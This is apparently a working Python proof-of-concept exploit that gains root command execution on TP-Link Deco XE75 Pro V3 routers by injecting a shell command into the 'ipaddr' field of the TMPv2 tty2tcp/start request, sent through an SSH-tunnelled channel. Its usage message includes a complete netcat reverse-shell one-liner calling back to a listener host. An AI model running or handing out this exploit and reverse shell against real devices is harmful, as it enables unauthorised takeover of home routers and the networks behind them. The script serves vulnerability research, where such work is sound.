#!/usr/bin/env python
"""
Deco XE75 Pro V3 authenticated root command execution via 0xC505 (tty2tcp/start)
based off research from UCR SecLab (CCS 2024 / Black Hat USA 2024)
"""
import hashlib
import json
import socket
import struct
import sys
import time
import zlib
import paramiko

OUTER = struct.Struct("!BBBBHBBII")
BUSINESS = struct.Struct("!BBHBBHIII")
CHECKSUM_PLACEHOLDER = 0x5A6B7C8D
TTY2TCP_START = 0xC505
REQUEST_TIMEOUT = 15

def tpacket(opcode, sequence, flag, payload=b"", total=None, payload_crc=None, offset=0):
    if total is None:
        total = len(payload)
    if payload_crc is None:
        payload_crc = zlib.crc32(payload)
    inner = BUSINESS.pack(1, 2, opcode, flag, 0, sequence, payload_crc, total, offset)
    outer = OUTER.pack(1, 1, 5, 0, len(inner) + len(payload), 0, 0, 0, CHECKSUM_PLACEHOLDER)
    frame = bytearray(outer + inner + payload)
    struct.pack_into("!I", frame, 12, zlib.crc32(frame))
    return bytes(frame)

def tpull(opcode, sequence, offset=0):
    return tpacket(opcode, sequence, 4, offset=offset)

def tparse(frame):
    _, _, _, _, size, _, _, _, checksum = OUTER.unpack_from(frame)
    checked = bytearray(frame)
    struct.pack_into("!I", checked, 12, CHECKSUM_PLACEHOLDER)
    _, _, opcode, flag, _, sequence, payload_crc, total, offset = BUSINESS.unpack_from(frame, 16)
    return dict(opcode=opcode, flag=flag, sequence=sequence,
                payload_crc=payload_crc, total=total, offset=offset,
                payload=frame[36:])

def send(chan, data, deadline):
    chan.settimeout(max(0.1, deadline - time.monotonic()))
    chan.sendall(data)

def recv_exact(chan, n, deadline):
    buf = bytearray()
    while len(buf) < n:
        chan.settimeout(max(0.1, deadline - time.monotonic()))
        chunk = chan.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("Channel closed")
        buf.extend(chunk)
    return bytes(buf)

class TMPv2Session:
    def __init__(self, channel):
        self.chan = channel
        self.seq = 0

    def associate(self):
        deadline = time.monotonic() + REQUEST_TIMEOUT
        send(self.chan, bytes.fromhex("01010100"), deadline)
        reply = recv_exact(self.chan, 4, deadline)
        send(self.chan, bytes.fromhex("01010200"), deadline)
        token = self._exchange(1, b"")
        return token

    def _exchange(self, opcode, payload):
        self.seq += 1
        seq = self.seq
        deadline = time.monotonic() + REQUEST_TIMEOUT
        send(self.chan, tpacket(opcode, seq, 2, payload), deadline)
        assembled = bytearray()
        while True:
            header = recv_exact(self.chan, 16, deadline)
            size = int.from_bytes(header[4:6], "big")
            body = recv_exact(self.chan, size, deadline)
            reply = tparse(header + body)
            if reply["flag"] == 3:
                time.sleep(0.05)
                send(self.chan, tpull(opcode, seq, len(assembled)), deadline)
                continue
            assembled.extend(reply["payload"])
            if len(assembled) >= reply["total"]:
                return bytes(assembled[:reply["total"]])
            send(self.chan, tpull(opcode, seq, len(assembled)), deadline)

    def exec_cmd(self, command):
        # cmd = "tty2tcp -s " .. params.ipaddr .. " -p " .. params.port .. " ..."
        payload = f"127.0.0.1; {command} #"
        req = json.dumps({
            "method": "do",
            "params": {
                "ipaddr": payload,
                "port": "1234"
            }
        }, separators=(",", ":"))
        raw = self._exchange(TTY2TCP_START, req.encode())
        return json.loads(raw.decode("latin-1"))

def main():
    if len(sys.argv) < 5:
        print(f"Usage: {sys.argv[0]} <host> <tplink_email> <tplink_password> <command>")
        print(f"")
        print(f"  {sys.argv[0]} 192.168.1.1 user@mail.com pass123 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.1.13 4444 >/tmp/f'")
        sys.exit(1)

    host = sys.argv[1]
    email = sys.argv[2]
    password = sys.argv[3]
    command = sys.argv[4]
    port = 20001
    username = hashlib.sha1(email.encode()).hexdigest()
    print(f"[*] Target: {host}:{port}")
    print(f"[*] Command: {command}")
    print()
    print("[1] Connecting SSH...")
    sock = socket.create_connection((host, port), timeout=10)
    transport = paramiko.Transport(sock)
    transport.start_client(timeout=10)
    print("[2] Authenticating...")
    transport.auth_password(username, password, fallback=False)
    print("[3] Opening channel to 127.0.0.1:20002 (for tmpsvr)...")
    channel = transport.open_channel(
        "direct-tcpip",
        ("127.0.0.1", 20002),
        ("127.0.0.1", 0),
        timeout=10
    )

    print("[4] TMPv2 association + token...")
    session = TMPv2Session(channel)
    token = session.associate()
    print(f"    Token: {token.hex()}")
    print(f"[5] Sending opcode 0xC505 with injected command...")
    result = session.exec_cmd(command)
    print(f"    Response: {json.dumps(result, indent=2)}")
    print()
    if result.get("error_code") == 0:
        print("[+] Command dispatched successfully.")
    else:
        print(f"[-] Got error_code: {result.get('error_code')}")

    transport.close()
    print("[*] Done.")

if __name__ == "__main__":
    main()